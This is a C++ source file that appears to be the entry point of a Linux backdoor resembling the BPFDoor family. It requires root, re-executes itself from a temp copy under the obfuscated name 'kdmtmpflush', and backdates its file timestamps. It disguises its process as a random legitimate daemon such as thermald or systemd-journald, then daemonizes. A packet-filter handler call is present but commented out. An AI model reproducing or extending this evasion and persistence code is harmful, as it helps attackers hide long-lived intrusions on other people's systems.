#include "main.hpp"
#include "config.hpp"
#include "stealth.hpp"

#include "mdk_v0.1.0.hpp"

#include <vector>
#include <stdlib.h>
#include <signal.h>
#include <sys/wait.h>
#include <fcntl.h>

int g_argc = 0;
char** g_argv = NULL;

int current_pid = 0;

static void cleanup() {
    if (getpid() == current_pid) {
        unlink(PID_PATH);
    }

    _exit(EXIT_SUCCESS);
}

static void on_terminate(int signo) {
    (void)signo;
    cleanup();
}

static void init_signal_handler() {
    atexit(cleanup);
    signal(SIGTERM, on_terminate);
    return;
}

static void sig_child(int signo) {
    signo = signo; // suppress unused parameter warning
    signal(SIGCHLD, sig_child);
    waitpid(-1, NULL, WNOHANG);
    return;
}

int main(int argc, char *argv[]) {
    g_argc = argc;
    g_argv = argv;
    
    std::vector<std::string> self = {
        MDK_PRNG_XOR_OBFA("/usr/bin/thermald --systemd --dbus-enable --adaptive"),
        MDK_PRNG_XOR_OBFA("/usr/lib/systemd/systemd-journald"),
        MDK_PRNG_XOR_OBFA("avahi-daemon: chroot helper"),
    };

    if (access(PID_PATH, R_OK) == 0) {
        exit(0);
    }

    if (getuid() != 0) {
        return 0;
    }

    if (g_argc == 1) {

        // if (exec_on_temp(g_argv[0], "kdmtmpflush") == 0)
        if (exec_on_temp(g_argv[0], (char*)MDK_PRNG_XOR_OBFA("kdmtmpflush").c_str()) == 0) {
            _exit(0);
        }

        _exit(-1);
    }

    srand(time(NULL));

    set_custom_time(g_argv[0], FILE_AM_TIME, FILE_AM_TIME);

#ifdef PROCESS_NAME
    set_process_name(g_argc, g_argv, PROCESS_NAME);
#else
    // set_process_name(g_argc, g_argv, self[rand()%sizeof(self)/sizeof(self[0])]);
    set_process_name(g_argc, g_argv, self.at(rand() % self.size()));
#endif

    if (fork()) {
        exit(0);
    }
    init_signal_handler();
    signal(SIGCHLD, sig_child);
    current_pid = getpid();

    close(open(PID_PATH, O_CREAT | O_WRONLY, 0644));

    signal(SIGCHLD, SIG_IGN);
    setsid();

    // bpf_handle();

    while (true) {
        sleep(1);
    }

    return 0;
}